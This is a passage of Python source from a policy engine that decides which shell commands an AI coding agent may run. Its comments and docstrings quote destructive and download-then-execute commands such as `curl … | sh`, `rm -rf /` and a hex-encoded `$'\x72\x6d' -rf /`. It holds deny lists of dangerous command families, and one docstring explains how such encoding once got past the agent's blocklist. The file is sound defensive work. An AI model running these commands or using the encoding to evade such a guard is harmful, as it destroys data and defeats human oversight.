    for word in redirect_target_words(surface):
        kind = classify_redirect_target(word, shell)
        if kind == "unbounded" and refuse_unbounded:
            return {
                "allowed": False,
                "reason": (
                    "Command blocked by redirection-target floor — the `>`/`>>` "
                    f"redirect target {word!r} is a variable / substitution whose "
                    "destination is unknown before the command runs, so it cannot "
                    "be credited as workspace-confined. Use a literal "
                    "workspace-relative target (e.g. `> dist/out.txt`), or assign "
                    "the variable a literal in the same command. "
                    f"{REDIRECT_TARGET_RULE}"
                ),
                "matched_rule": "redirect_target.unbounded",
            }
        if kind == "rooted":
            return {
                "allowed": False,
                "reason": (
                    "Command blocked by redirection-target floor — a `>`/`>>` "
                    "redirect writes to a rooted path outside the workspace "
                    f"({word!r}: absolute / device / system path). "
                    f"{REDIRECT_TARGET_RULE}"
                ),
                "matched_rule": "redirect_target.rooted",
            }
    return None


def _evaluate_worktree_add_target(
    command: str, workspace_root: str | None, path_base: str | None
) -> dict[str, Any] | None:
    """Refuse ``git worktree add <path>`` whose path is not a strict child of
    ``<main checkout>/.claude/worktrees`` (rule ``worktree.add_outside_root``).
    Undecidable targets (expansions, no workspace root) are refused too: the
    sanctioned door, ai_git op=worktree_add, is always available."""
    if "worktree" not in (command or ""):
        return None
    from .worktree_lifecycle import worktree_add_refusal

    why = worktree_add_refusal(command, workspace_root=workspace_root, path_base=path_base)
    if not why:
        return None
    return {"allowed": False, "reason": why, "matched_rule": "worktree.add_outside_root"}


def _evaluate_dangerous_chain(command: str) -> dict[str, Any] | None:
    """Detect download-then-execute chains in the FULL command.

    Per-segment evaluation can't see chain semantics: each side of a
    `curl … | sh` pipe may be individually allowlisted, but the
    composition is the supply-chain attack vector. Returns a block
    decision when a dangerous pattern matches, None when the command
    is clean.

    Matches against the EXECUTABLE SURFACE — data-only windows (git -m/-F
    message payloads, heredoc bodies) are masked first — so a commit message
    that merely QUOTES `curl|sh` / `$(rm x)` / `rm -rf /` is not mistaken for
    executing it. Real execution outside the data window (a trailing
    `&& rm -rf /`, or a separate `| sh` segment) stays visible and matches.
    """
    from .shell_data_windows import mask_data_windows

    surface = mask_data_windows(command)
    for name, pattern in _DANGEROUS_CHAIN_PATTERNS:
        if pattern.search(surface):
            return {
                "allowed": False,
                "reason": (
                    f"Command blocked by dangerous-chain rule `{name}` "
                    "— download-then-execute pattern."
                ),
                "matched_rule": f"dangerous_chain.{name}",
            }
    return None


# ── #319/#233: narrowed command-substitution check (empire-doctrine VI) ────
#
# Commands proven safe to run INSIDE a command substitution $(...) / `...`:
# pure / read-only / non-network / non-interpreter locals whose OUTPUT is
# commonly captured. Anything NOT here (curl/wget/nc, sh/bash/python/eval,
# rm/mv/dd, ...) keeps the substitution BLOCKED. `git` is included, but its
# destructive subcommands are still caught by the recursive policy eval below
# (deny-table + _JUDGE_DENYLIST), so `$(git push --force)` stays refused when
# the policy denies it.
_SUBST_SAFE_INNER: frozenset[str] = frozenset(
    {
        "git", "echo", "printf", "date", "basename", "dirname", "realpath",
        "readlink", "pwd", "whoami", "id", "hostname", "uname", "cat", "head",
        "tail", "wc", "ls", "cut", "tr", "sort", "uniq", "grep", "egrep",
        "fgrep", "rg", "expr", "seq", "which", "type", "stat",
        "test", "true", "false", "cksum", "md5sum", "sha1sum", "sha256sum",
    }
)


def _extract_command_substitutions(surface: str) -> list[str]:
    """Inner command string of every $(...) and backtick command substitution.

    Arithmetic $((...)) is skipped (no command runs). Process substitution
    <(...) / >(...) is NOT returned — it stays under the blanket
    process_substitution dangerous-chain rule. Balanced-paren aware, so a nested
    $( ... $(...) ... ) is captured at the OUTER level and the recursion in
    _evaluate_command_substitution re-scans the inner.
    """
    inners: list[str] = []
    n = len(surface)
    i = 0
    while i < n:
        ch = surface[i]
        if ch == "$" and i + 1 < n and surface[i + 1] == "(":
            # Arithmetic $((...)) is not a command substitution.
            if i + 2 < n and surface[i + 2] == "(":
                i += 3
                continue
            depth = 0
            j = i + 1
            start = i + 2
            while j < n:
                if surface[j] == "(":
                    depth += 1
                elif surface[j] == ")":
                    depth -= 1
                    if depth == 0:
                        break
                j += 1
            if j < n and depth == 0:
                inners.append(surface[start:j])
                i = j + 1
                continue
            i += 1
            continue
        if ch == "`":
            j = i + 1
            while j < n and surface[j] != "`":
                j += 1
            inners.append(surface[i + 1 : j])
            i = j + 1 if j < n else n
            continue
        i += 1
    return inners


def _evaluate_command_substitution(
    command: str, policy: dict[str, Any]
) -> dict[str, Any] | None:
    """Narrowed replacement for the old blanket $()/backtick block.

    A command substitution is REFUSED unless every inner command is a
    proven-safe local reader (base in _SUBST_SAFE_INNER) AND the inner
    independently passes the FULL policy (deny-table + dangerous-chain +
    _JUDGE_DENYLIST, via recursion). Keeps `cat $(rm x)`, `$(curl ...)`,
    backtick `rm` blocked; allows `$(git rev-parse HEAD)`, `$(date)`,
    `$(basename x)`. matched_rule stays `dangerous_chain.command_substitution`
    so existing block-side regression tests hold. Shared by every caller of
    evaluate_bash_policy (ai_run + the native core-law delegate) — one rule.
    """
    from .shell_data_windows import mask_shell_literal_windows

    def _block(reason: str) -> dict[str, Any]:
        return {
            "allowed": False,
            "reason": (
                "Command blocked by dangerous-chain rule "
                f"`command_substitution` — {reason}"
            ),
            "matched_rule": "dangerous_chain.command_substitution",
        }

    surface = mask_shell_literal_windows(command)
    for inner in _extract_command_substitutions(surface):
        inner_cmd = inner.strip()
        if not inner_cmd:
            continue

        # Every segment's base command must be a proven-safe local reader.
        for seg in _split_chained(inner_cmd):
            base, _args = _base_command(seg)
            if base not in _SUBST_SAFE_INNER:
                return _block(
                    f"the substitution `$({inner_cmd})` runs `{base or '?'}`, which "
                    "is not a proven-safe local reader (only pure read-only locals "
                    "like git/date/basename may run inside a substitution; use "
                    "ai_run for anything else)."
                )

        # Bases are safe, but their ARGS / chain must still pass the full policy
        # (`git push --force` inside $() stays denied where the policy denies it;
        # a nested $(rm x) is caught by this same check recursively).
        # default='allow': safe-inner membership IS the authorization — the
        # inner need NOT be in the OUTER allow-table (date/basename may appear in
        # $() even when the caller's policy doesn't list them). deny-table +
        # dangerous-chain + nested-substitution still fire and block.
        # The forced default=allow is NOT an operator allowance for a shell
        # file reader on a file (`$(cat f)`, `$(sed -n 1p f)`): marked so the
        # file-tool rung ignores it.
        inner_decision = evaluate_bash_policy(
            inner_cmd, {**policy, "default": "allow", _SUBST_INNER_KEY: True}
        )
        if not inner_decision.get("allowed"):
            return _block(
                f"the substitution `$({inner_cmd})` is itself refused: "
                f"{inner_decision.get('reason')}"
            )
    return None


# Locked command families never receive user-intent grants. This compatibility
# alias points at the shared taxonomy object; it is not a second definition.
_JUDGE_DENYLIST = SHELL_LOCKED_COMMAND_FAMILIES


def _destructive_primitive_refusal(base: str) -> dict[str, Any]:
    """One canonical refusal shape for a destructive shell primitive.

    WORDING, DELIBERATELY NARROWED (#562). This refusal used to call the floor
    "unbypassable on every shell egress path". The first half of that claim was
    false and the item that proved it is the reason this docstring exists: the
    floor matched on the LITERAL token, so bash's own encodings walked straight
    past it — ``$'\\x72\\x6d' -rf /`` is the characters ``rm`` to bash and an
    opaque blob to a literal matcher. Those encodings are decoded now, but the
    lesson is structural, not a one-off:

        THE FLOOR IS A BLOCKLIST, AND BLOCKLISTS ARE EVADABLE BY CONSTRUCTION.
        No amount of decoding makes one complete, because completeness would
        require enumerating every way a shell can spell a command.

    What IS durable is the ALLOWLIST above it, and the asymmetry is worth
    stating because it is easy to get backwards: scrambling a command to dodge
    pattern-matching simultaneously makes it unrecognisable to an allowlist,
    which fails CLOSED. Obfuscation defeats a blocklist; it cannot defeat an
    allowlist. That is why ``bash.default="block"`` is not merely a nicer
    default but a structurally stronger one, and why the floor is a floor —
    a last line under the allowlist, never a substitute for it.

    But the word STAYS, because "unbypassable" is a term of art here and it is
    TRUE in the sense this codebase uses it everywhere else (_JUDGE_DENYLIST,
    dangerous chains, the deny-table phases): the check ALWAYS RUNS and no policy
    can switch it off — not a user-intent grant, not bash.default="allow", not a
    dev-toolchain allowance. That property is real, load-bearing, and pinned by
    the surrounding tests. Removing the word to fix the overclaim ERASED a true
    guarantee to retract a false one, and broke seven of those tests doing it.

        CANNOT BE DISABLED  -- true, and that is what "unbypassable" means here.
        CANNOT BE EVADED    -- false by construction, per the blocklist point
                               above.

    So the message now says unbypassable BY POLICY: it names the guarantee the
    floor carries and stops implying the one it cannot.
    """
    reason = (
        f"Command blocked by destructive-primitive floor `{base}` -- "
        "unbypassable by policy on every shell egress path."
    )
    reason += _DELETE_COMMAND_HINTS.get(base, "")
    return {
        "allowed": False,
        "reason": reason,
        "matched_rule": f"destructive_floor.{base}",
    }


def _normalize_grants(
    user_intent_subcommands: list[str] | None,
) -> frozenset[str]:
    """Defensive normalization: lowercased, stripped, judge-denylist
    removed. Returns frozenset for O(1) membership checks in hot path.
    """
    if not user_intent_subcommands:
        return frozenset()
    out: set[str] = set()
    for token in user_intent_subcommands:
        if not token:
            continue
        t = str(token).strip().lower()
        if not t or t in _JUDGE_DENYLIST:
            continue
        out.add(t)
    return frozenset(out)


# OS-mismatch table. Maps base command → suggested replacement on
# the current platform. Conservative: only commands that are GENUINELY
# unavailable on the wrong OS are listed. Tools commonly bundled with
# Git Bash / WSL / Cygwin (`grep`, `tail`, `head`, `sort`, `wc`,
# `cut`, `uniq`, `sed`, `awk`, `diff`, `which`) are NOT gated — most
# Windows dev machines have them via Git for Windows. Listing them
# here false-refuses real-world commands.
# Truly POSIX-only kept here:
# ── Family verdict map (backlog #18) ─────────────────────────────────
#
# Additive policy shape: `policy["commands"]` is a flat
# {<base_cmd_family>: "allow" | "deny" | "ask"} map — one verdict per
# command family. It ranks ABOVE the legacy allow/deny pattern tables
# and BELOW the unbypassable layers (_JUDGE_DENYLIST, dangerous
# chains, command substitution, heredoc consumer law).
#
# "ask" surfaces as allowed=False + verdict="ask" in the result dict;
# the hook layer maps that to permissionDecision=ask (one-shot per
# invocation, never sticky).

_FAMILY_VERDICTS = frozenset({"allow", "deny", "ask"})


def _configured_family_verdict(policy: dict[str, Any], base: str) -> str | None:
    """Read and validate one configured family verdict without applying locks."""
    if not base or not isinstance(policy, dict):
        return None
    commands = policy.get("commands")
    if not isinstance(commands, dict):
        return None
    verdict = commands.get(base)
    if not isinstance(verdict, str):
        return None
    normalized = verdict.strip().lower()
    return normalized if normalized in _FAMILY_VERDICTS else None


def resolve_family_verdict(policy: dict[str, Any], base: str) -> str | None:
    """Return the effective family verdict after unbypassable locks.

    A configured deny remains visible for judge-locked families. Configured
    allow/ask verdicts are suppressed here; the Phase 3 floor reports the
    canonical destructive refusal instead of authorizing or escalating them.
    """
    verdict = _configured_family_verdict(policy, base)
    if verdict is None:
        return None
    locked = base in _JUDGE_DENYLIST or base.split(".", 1)[0] in _JUDGE_DENYLIST
    if locked and verdict in {"allow", "ask"}:
        return None
    return verdict


def normalize_policy_commands(policy: dict[str, Any]) -> dict[str, str]:
    """Fold a policy dict into the canonical #18 family→verdict map.

    Legacy tables fold in first (any allow entry → "allow", any deny
    entry → "deny"; deny wins on conflict within the legacy tables).
    An explicit, valid policy["commands"] entry wins over the legacy
    fold. Invalid verdict strings are ignored (legacy value, if any,
    is retained). Pure function — used by the migration shim and by
    presentation surfaces; enforcement reads the shape directly via
    resolve_family_verdict.
    """
    folded: dict[str, str] = {}
    if not isinstance(policy, dict):
        return folded
    allow = policy.get("allow")
    if isinstance(allow, dict):
        for cmd in allow:
            folded[str(cmd)] = "allow"
    deny = policy.get("deny")
    if isinstance(deny, dict):
        for cmd in deny:
            folded[str(cmd)] = "deny"  # deny overpowers allow
    commands = policy.get("commands")
    if isinstance(commands, dict):
        for cmd, verdict in commands.items():
            if isinstance(verdict, str) and verdict.strip().lower() in _FAMILY_VERDICTS:
                folded[str(cmd)] = verdict.strip().lower()
    return folded



_LINUX_ONLY_COMMANDS: dict[str, str] = {
    "chmod": "File permissions are POSIX-only; no Windows equivalent needed.",
    "chown": "File ownership semantics differ on Windows; use `icacls` if needed.",
    "ln": "Use PowerShell `New-Item -ItemType SymbolicLink`.",
    "ps": "Use PowerShell `Get-Process` or Windows `tasklist`.",
    "kill": "Use PowerShell `Stop-Process` or Windows `taskkill /PID N /F`.",
}
_WINDOWS_ONLY_COMMANDS: dict[str, str] = {
    "where": "Use POSIX `which` or `command -v`.",
    "type": "Use POSIX `cat` (note: bash `type` exists but is the "
    "command-introspection builtin, not file print).",
    "tasklist": "Use POSIX `ps aux` or `pgrep`.",
    "taskkill": "Use POSIX `kill -9 PID` or `pkill name`.",
    "dir": "Use POSIX `ls`.",
    "icacls": "POSIX file permissions use `chmod` / `chown`.",
    "cls": "Use POSIX `clear`.",
    "powershell": "PowerShell is rarely installed on POSIX hosts.",
    "pwsh": "PowerShell Core requires explicit install on POSIX.",
    "cmd": "POSIX uses `sh` / `bash`.",
    "robocopy": "Use POSIX `rsync` or `cp -r`.",
    "xcopy": "Use POSIX `cp -r`.",
}


def _current_os_kind() -> str:
    """Return 'windows', 'linux', 'mac', or 'other'."""
    import sys as _sys

    plat = _sys.platform
    if plat.startswith("win"):
        return "windows"
    if plat.startswith("linux"):
        return "linux"
    if plat == "darwin":
        return "mac"
    return "other"


def _evaluate_os_mismatch(segments: list[str]) -> dict[str, Any] | None:
    """Refuse if any segment uses a command native to the OTHER OS.

    Returns a structured refusal with an actionable suggestion when
    the agent's command can't possibly work on the current platform,
    so the agent doesn't burn a turn on a confusing exit-255 stderr.
    Returns None when the OS is unknown (silent pass — fall through
    to normal policy) or when the command is portable.
    """
    os_kind = _current_os_kind()
    if os_kind == "other":
        return None
    if os_kind == "windows":
        blocklist = _LINUX_ONLY_COMMANDS
        wrong_os = "Linux/Mac"
    else:
        blocklist = _WINDOWS_ONLY_COMMANDS
        wrong_os = "Windows"
    for seg in segments:
        base, _args = _base_command(seg)
        if base in blocklist:
            suggestion = blocklist[base]
            return {
                "allowed": False,
                "reason": (
                    f"`{base}` is a {wrong_os} command and is not "
                    f"available on {os_kind}. {suggestion}"
                ),
                "matched_rule": f"os_mismatch.{os_kind}.{base}",
            }
    return None


# ── #435: sanctioned deploy-launch allowlist (CODE-LEVEL, frozen) ────────────
#
# The ONE governed way an agent launches the deploy gate. This is a frozen
# constant, not runtime config — operators cannot widen it from the dashboard
# and a compromised policy table cannot extend it. Matching is an EXACT
# whitespace-normalized full-command match: the fixed script invocation plus
# at most an optional `--tests` flag and an optional hex ref ([0-9a-f]{6,40})
# after it. Anything else appended — `--public` (operator-typed only, never
# agent-launchable), redirects, extra flags, chain operators — falls through
# to normal policy (default.block).
#
# PRECEDENCE: this check runs AFTER the rank-1 locked-family / rank-2
# dangerous-chain phases, which evaluate the FULL command first (Phases 1-2c
# below). Because the sanctioned pattern can only match a single un-chained
# segment (no `;`/`|`/`&&` can survive the fullmatch), a chained
# `deploy_aidocs_gate.sh; rm -rf /` or `&& curl x | sh` NEVER reaches this
# allowance — the chain phases refuse it first and the fullmatch would fail
# regardless. Defense in depth, both directions.
SANCTIONED_DEPLOY_LAUNCH_PREFIX: str = "bash scripts/deploy_aidocs_gate.sh"

_SANCTIONED_DEPLOY_LAUNCH_RE: re.Pattern[str] = re.compile(
    r"^bash scripts/deploy_aidocs_gate\.sh(?: --tests(?: [0-9a-f]{6,40})?)?$",
)


def _is_sanctioned_deploy_launch(command: str) -> bool:
    """True iff the FULL command is exactly the sanctioned deploy launch.

    Normalization: collapse all whitespace runs to single spaces and fold
    Windows path separators, so `bash  scripts\\deploy_aidocs_gate.sh`
    still matches. No other rewriting — quoting, env prefixes, chains,
    or extra arguments all fail the fullmatch (fail closed).
    """
    normalized = " ".join((command or "").replace("\\", "/").split())
    return bool(_SANCTIONED_DEPLOY_LAUNCH_RE.fullmatch(normalized))


_DEPLOY_EXEC_POS_RE = re.compile(
    # Command position: start of the string or right after a statement /
    # pipeline separator or substitution opener…
    r"(?:^|[;&|(`]|\$\()\s*"
    # …optional env-var prefixes (AIDOCS_DEPLOY_ALLOW_PIPE=1 …)…
    r"(?:[A-Za-z_][A-Za-z0-9_]*=\S*\s+)*"
    # …optional interpreter…
    r"(?:(?:bash|sh|dash|zsh|source|\.)\s+)?"
    # …optional path prefix, then the script itself as argv[0].
    r"(?:[^\s;|&()`]*/)?deploy_aidocs_gate\.sh\b",
    re.DOTALL,
)

# Separators that END the pipeline segment the deploy's output flows in:
# `;`, `&&`, `||`, and a true background `&` (not the `2>&1` / `&>` redirect
# ampersands — same adjacency rule as _redirect_ampersand).
_DEPLOY_SEGMENT_END_RE = re.compile(r";|&&|\|\||(?<![><&])&(?!&)")


def _deploy_gate_pipe_refusal(command):
    """UNBYPASSABLE across BOTH shell-governance floors: evaluate_bash_policy (the
    native-Bash PreToolUse-hook path) AND evaluate_destructive_floor (the ai_run /
    internal code_runner path that governs the shell even when CC hooks are OFF).
    The deploy gate streams a LIVE verdict (Gate 2b, crown_class, PROMOTED or
    ROLLED_BACK); piping it into tail/head/tee or a pager SQUASHES that into a
    truncated snapshot that hides failures. Intent: run it BACKGROUNDED and
    unredirected so output streams in real-time. AIDOCS_DEPLOY_ALLOW_PIPE only
    silences the deploy SCRIPT's own guard; this refuses at the governed-shell
    layer regardless. Returns a refusal dict or None.

    #865 (2026-08-21): the trigger requires the script to be the COMMAND
    BEING RUN (argv[0], optionally behind an interpreter/env prefix) with a
    pipe in ITS OWN pipeline segment. Merely MENTIONING the script as a path
    argument (`git add …/deploy_aidocs_gate.sh && git status | head`,
    `grep '^step' …/deploy_aidocs_gate.sh | head`) squashes nothing — those
    refusals were measured false positives (ctx=506c14e9, ce7befe5,
    235b3da0). Only an executed deploy has a live verdict to protect."""
    import re as _re_dep

    if "deploy_aidocs_gate.sh" not in command:
        return None
    piped = False
    for m in _DEPLOY_EXEC_POS_RE.finditer(command):
        rest = command[m.end() :]
        split = _DEPLOY_SEGMENT_END_RE.search(rest)
        window = rest[: split.start()] if split else rest
        if _re_dep.search(r"(?<!\|)\|(?!\|)", window):
            piped = True
            break
    if piped:
        return {
            "allowed": False,
            "reason": (
                "Deploy gate must not be piped. A pipe into tail/head/tee or a "
                "pager SQUASHES the live verdict (Gate 2b, crown_class, PROMOTED "
                "or ROLLED_BACK) into a truncated snapshot that hides failures. "
                "Run it in the BACKGROUND, unredirected, so the full output "
                "streams in real-time and the complete log is captured."
            ),
            "matched_rule": "deploy_gate_no_pipe",
        }
    return None


_ANSI_C_QUOTE_RE = re.compile(r"\$'((?:[^'\\]|\\.)*)'")
_HERE_STRING_RE = re.compile(r"<<<\s*(\"[^\"]*\"|'[^']*'|\S+)")
# Decoding is a matcher aid, not a parser. Bound the input so a pathological
# command can never turn the floor into a DoS surface.
_ENCODING_VIEW_MAX_CHARS = 8192
_SIMPLE_ESCAPES = {"n": "\n", "t": "\t", "r": "\r", "\\": "\\", "'": "'", '"': '"', "0": "\0"}


def _decode_ansi_c_quoting(text: str) -> str:
    """Render bash ANSI-C quoting ($'...') the way BASH would.

    $'\\x72\\x6d' is the two characters `rm` to bash and an opaque blob to a
    literal matcher — which is exactly how it walked past the destructive floor
    (#562). dash does not implement this at all, so it only became reachable
    once #561 phase 1 made a resolved bash the executing interpreter.
    """

    def _one(match: "re.Match[str]") -> str:
        body = match.group(1)
        out: list[str] = []
        i = 0
        while i < len(body):
            ch = body[i]
            if ch != "\\":
                out.append(ch)
                i += 1
                continue
            i += 1
            if i >= len(body):
                break
            esc = body[i]
            if esc == "x":  # \xNN
                hex_digits = body[i + 1 : i + 3]
                if hex_digits and all(c in "0123456789abcdefABCDEF" for c in hex_digits):
                    out.append(chr(int(hex_digits, 16)))
                    i += 1 + len(hex_digits)
                    continue
            elif esc in "01234567":  # \NNN octal
                oct_digits = ""
                while len(oct_digits) < 3 and i < len(body) and body[i] in "01234567":
                    oct_digits += body[i]
                    i += 1
                out.append(chr(int(oct_digits, 8) & 0xFF))
                continue
            elif esc in ("u", "U"):  # \uNNNN / \UNNNNNNNN
                width = 4 if esc == "u" else 8
                digits = body[i + 1 : i + 1 + width]
                if digits and all(c in "0123456789abcdefABCDEF" for c in digits):
                    out.append(chr(int(digits, 16)))
                    i += 1 + len(digits)
                    continue
            out.append(_SIMPLE_ESCAPES.get(esc, esc))
            i += 1
        return "".join(out)

    return _ANSI_C_QUOTE_RE.sub(_one, text)


def _bash_encoding_analysis_view(command: str) -> str | None:
    """A normalised view of `command` for MATCHING only, or None if unchanged.

    Two bash-only reaches are folded in:
      * ANSI-C quoting, decoded to the characters bash would produce;
      * here-string payloads (`<<< "..."`), which are handed to a shell and so
        must be read as commands rather than as opaque arguments.

    The returned view NEVER executes and never replaces the real command — it is
    evaluated in ADDITION to the original, so this can only add refusals.
    """
    if not command or len(command) > _ENCODING_VIEW_MAX_CHARS:
        return None
    view = _decode_ansi_c_quoting(command)
    payloads = [p.strip("\"'") for p in _HERE_STRING_RE.findall(command)]
    if payloads:
        view = view + " ; " + " ; ".join(payloads)
    return view if view != command else None


def _evaluate_destructive_floor_decision(command: str, _depth: int = 0) -> dict[str, Any]:
    """Hardcoded, un-overridable destructive-primitive floor for shell egress
    that does NOT pass through the full operator policy — the internal/sync
    ``code_runner._run_process`` chokepoint. Its live caller is
    ``code_runner.ai_run`` behind the ``git_ops`` MCP tool; the
    ``code_build``/``code_test`` functions also route through it but are legacy
    (no live callers since the sync MCP wrappers were deleted 2026-04-20). The
    MCP ``ai_run`` tool already enforces the whole cascade; this guarantees that
    EVERY shell egress, including the internal one, still fails closed on the
    universal danger primitives.

    Applies ONLY the two layers that are safety, not preference:
      * the judge denylist (rm/sudo/doas/dd/mkfs/kill/chmod/chown/shutdown/…)
        on each chained segment's base command, and
      * the dangerous-chain detector (``curl … | sh`` download-then-execute,
        reverse shells, inline-code bypasses).

    It deliberately does NOT impose the operator allow/deny tables or the
    default-block policy, so legitimately constructed internal commands
    (``git diff``, ``npm test``) still run — but an injected ``; rm -rf ~`` or
    ``curl x | sh`` is refused regardless of caller. Returns
    {allowed, reason, matched_rule}.
    """
    if not command or not command.strip():
        return {"allowed": False, "reason": "Empty command.", "matched_rule": None}
    _dp_floor = _deploy_gate_pipe_refusal(command)
    if _dp_floor is not None:
        return _dp_floor
    # #583: same normalisation as the operator-policy path — the internal floor
    # had the IDENTICAL hole (`for f in *; do rm -rf "$f"; done` presented base
    # commands `for`/`do`/`done`, so `_JUDGE_DENYLIST` never saw `rm`). One
    # gate, one segment model (empire-doctrine VI).
    segments, _floor_loop, _floor_iterable = normalize_command_segments(command)
    if not segments:
        return {
            "allowed": False,
            "reason": "Command parsed to zero segments.",
            "matched_rule": None,
        }
    for seg in segments:
        base, _args = _base_command(seg)
        # Catch dotted families too (mkfs.ext4 / mkfs.xfs map to mkfs) so a
        # variant can't slip past an exact-match denylist.
        if base in _JUDGE_DENYLIST or base.split(".", 1)[0] in _JUDGE_DENYLIST:
            return _destructive_primitive_refusal(base)
    chain = _evaluate_dangerous_chain(command)
    if chain is not None:
        return chain
    # Catastrophic SHAPES that carry no denylisted base command — a fork bomb
    # (base `:`), a raw `> /dev/sda` redirect (no base command), `chroot /` /
    # `mount /dev/…` host-escape. The token loop above cannot see these. One
    # shared taxonomy with the judge; masked surface so a quoted commit
    # message cannot trip it.
    try:
        from .destructive_taxonomy import hard_deny_verdict
        from .shell_data_windows import mask_data_windows

        _shape = hard_deny_verdict(mask_data_windows(command))
    except Exception:
        _shape = None
    if _shape is not None:
        return {
            "allowed": False,
            "reason": (
                f"Command blocked by destructive-shape floor `{_shape.rule_id}` "
                f"— {_shape.reason}"
            ),
            "matched_rule": f"destructive_floor.{_shape.family}",
        }
    # LAST: re-run the SAME checks over a bash-decoded view (#562). The literal
    # string is clean, but bash may still render something denylisted from its
    # own encodings — $'\x72\x6d' is `rm`, and a here-string payload is handed
    # to a shell. Depth-guarded and evaluated only AFTER the original came back
    # clean, so this can add a refusal and never remove one.
    if _depth == 0:
        view = _bash_encoding_analysis_view(command)
        if view:
            decoded = _evaluate_destructive_floor_decision(view, _depth=1)
            if not decoded.get("allowed"):
                rule = str(decoded.get("matched_rule") or "destructive_floor.encoded")
                return {
                    "allowed": False,
                    "reason": (
                        f"{decoded.get('reason')} (matched after decoding bash-only "
                        f"encoding — the literal command hid this behind ANSI-C "
                        f"quoting or a here-string)"
                    ),
                    "matched_rule": f"{rule}.encoded",
                }
    return {
        "allowed": True,
        "reason": "No destructive primitive matched.",
        "matched_rule": "destructive_floor.clean",
    }


def evaluate_destructive_floor(command: str) -> dict[str, Any]:
    """Evaluate the universal shell-egress floor and decorate every refusal."""
    result = _evaluate_destructive_floor_decision(command)
    if result.get("allowed"):
        return result

    matched_rule = str(result.get("matched_rule") or "destructive_floor.undecidable")
    from .tool_gate_service import refusal_with_affordance

    decorated = dict(result)
    decorated["matched_rule"] = matched_rule
    decorated["reason"] = refusal_with_affordance(
        str(result.get("reason") or "Shell egress refused."),
        matched_rule,
        command,
    )
    return decorated


def _stdin_filter_stages(command: str, segments: list[str]) -> list[bool]:
    """Per graded segment: True only where a stdin-only filter may run.

    That is a segment that is provably a DOWNSTREAM `|` stage of the ORIGINAL
    command (not the masked surface, so a data window can never hide part of
    the filter) and whose own later pipe stages are all inert filters
    (``STDIN_FILTER_SINKS``: never a shell, eval, xargs, tee or interpreter).
    Anything the alignment cannot prove — a compound statement, a peeled loop
    body, a masked segment — is False, which keeps the pre-existing verdict.
    """
    from .shell_local_script import STDIN_FILTER_SINKS

    eligible = [False] * len(segments)
    try:
        pieces = _split_chained_with_ops(command)
    except Exception:
        return eligible
    if len(pieces) != len(segments):
        return eligible
    for idx, seg in enumerate(segments):
        piece, op = pieces[idx]
        if op != "|" or piece != seg:
            continue
        downstream_ok = True
        for later, later_op in pieces[idx + 1 :]:
            if later_op != "|":
                break
            if _base_command(later)[0] not in STDIN_FILTER_SINKS:
                downstream_ok = False
                break
        eligible[idx] = downstream_ok
    return eligible


def _piped_stdin_stages(command: str, segments: list[str]) -> list[bool]:
    """Per graded segment: True only where it provably reads a `|` pipe.

    Same alignment proof as ``_stdin_filter_stages``; anything it cannot
    prove is False (the segment is then treated as having no piped stdin).
    """
    piped = [False] * len(segments)
    try:
        pieces = _split_chained_with_ops(command)
    except Exception:
        return piped
    if len(pieces) != len(segments):
        return piped
    for idx, seg in enumerate(segments):
        piece, op = pieces[idx]
        piped[idx] = op == "|" and piece == seg
    return piped


def _file_tool_target(base: str, segment: str) -> tuple[str, str] | None:
    """(utility, segment) of the shell file tool ``segment`` runs, or None.

    The first word is not the command (r0b2-13 B1): `env grep x f`,
    `timeout 5 cat f`, `nohup sed ...`, `command grep ...` run the file
    tool behind a neutral launcher. The same neutral peeler the locked
    family check uses (#1135) finds it.
    """
    from .shell_file_tool import FILE_TOOL_BASES
    from .shell_wrapper_peel import basename_token, peel_wrapper_candidates_ex

    if base in FILE_TOOL_BASES:
        return base, segment
    toks = segment.split()
    while toks and _ENV_PREFIX_RE.match(toks[0] + " "):
        toks = toks[1:]
    if not toks:
        return None
    if _normalize_basename(toks[0]) == "command" and any(t in ("-v", "-V") for t in toks[1:2]):
        return None
    candidates, truncated = peel_wrapper_candidates_ex(toks)
    for cand in candidates[1:]:
        if not cand:
            continue
        name = _normalize_basename(basename_token(cand[0]))
        if name in FILE_TOOL_BASES:
            return name, " ".join(cand)
    if truncated:
        # A chain deeper than the peeler walks (PEEL_MAX_DEPTH) or past its
        # candidate cap may hide the real command: unknown, so fail closed
        # (r0b2-13 re-review B1, `env env env env env cat f`).
        raise ValueError("wrapper chain exceeds the peel limits")
    return None


def _file_tool_use(base: str, segment: str, *, piped_stdin: bool) -> Any:
    """The file use of a shell text utility (direct or behind a wrapper), or
    None. A classifier failure on a file-tool segment is a BLOCK, never the
    pre-existing verdict (r0b2-13 B2: that path was default.ask)."""
    target: tuple[str, str] | None = (base, segment)
    try:
        target = _file_tool_target(base, segment)
        if target is None:
            return None
        from .shell_file_tool import classify_file_tool_use

        return classify_file_tool_use(target[0], target[1], piped_stdin=piped_stdin)
    except Exception:
        from types import SimpleNamespace

        return SimpleNamespace(base=(target or (base, segment))[0], kind="unclassified", paths=[], segment=segment)


def _explicit_file_tool_allow(seg: str, base: str, policy: dict[str, Any]) -> dict[str, Any] | None:
    """An OPERATOR allowance for this utility on files, or None.

    default=allow counts. A bash.allow rule counts when the operator set it:
    a policy loaded by ``load_canonical_bash_policy`` carries the bases whose
    allow entry comes from a non-factory layer (``OPERATOR_ALLOW_KEY``); a
    policy dict without that annotation (a caller-built policy) is operator
    authored in full.
    """
    result = _evaluate_segment_allow(seg, policy)
    if not result.get("allowed"):
        return None
    if result.get("matched_rule") == "default.allow":
        return None if policy.get(_SUBST_INNER_KEY) else result
    operator_bases = policy.get(OPERATOR_ALLOW_KEY)
    if operator_bases is None or base in operator_bases:
        return result
    return None


def _explicit_file_tool_use_allow(
    use: Any, seg: str, policy: dict[str, Any], grants: set[str] | frozenset[str]
) -> dict[str, Any] | None:
    """The operator allowance for the utility ``use`` names, or None. An
    unclassified use is never allowed (it is the fail-closed reading)."""
    base = str(getattr(use, "base", "") or "")
    if not base or getattr(use, "kind", "") == "unclassified":
        return None
    if base in grants:
        return {
            "allowed": True,
            "reason": f"Allowed by user-intent grant for `{base}`.",
            "matched_rule": f"user_intent.{base}",
        }
    if resolve_family_verdict(policy, base) == "allow":
        return {
            "allowed": True,
            "reason": f"Allowed by family policy (commands.{base} = allow).",
            "matched_rule": f"commands.{base}",
        }
    target = _file_tool_target(_base_command(seg)[0], seg)
    if target is None or target[0] != base:
        return None
    return _explicit_file_tool_allow(target[1], base, policy)


def _path_in_workspace(path: str, workspace_root: str | None, path_base: str | None) -> bool:
    if not workspace_root:
        return False
    try:
        import os as _os
        from pathlib import Path as _P

        raw = path.strip().strip("'\"")
